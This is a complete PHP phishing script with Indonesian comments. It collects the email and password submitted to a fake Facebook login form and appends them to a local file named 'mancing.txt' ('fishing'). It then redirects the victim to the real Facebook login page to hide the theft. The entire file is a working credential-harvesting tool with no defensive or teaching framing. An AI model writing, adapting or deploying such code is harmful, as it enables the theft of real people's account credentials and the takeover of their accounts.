<?php
// Ambil input
$user = $_POST ['email' ] ;
$pass = $_POST [ 'pass' ] ;

// Simpan ke file phishing.txt
$file = fopen ("mancing.txt", "a");
fwrite ($file, "Email: " . $user . " | Password: " . $pass . "\n") ;
fclose ($file);

// Redirect ke Facebook asli
header ("Location: https://www.facebook.com/login/");
exit () ;
?>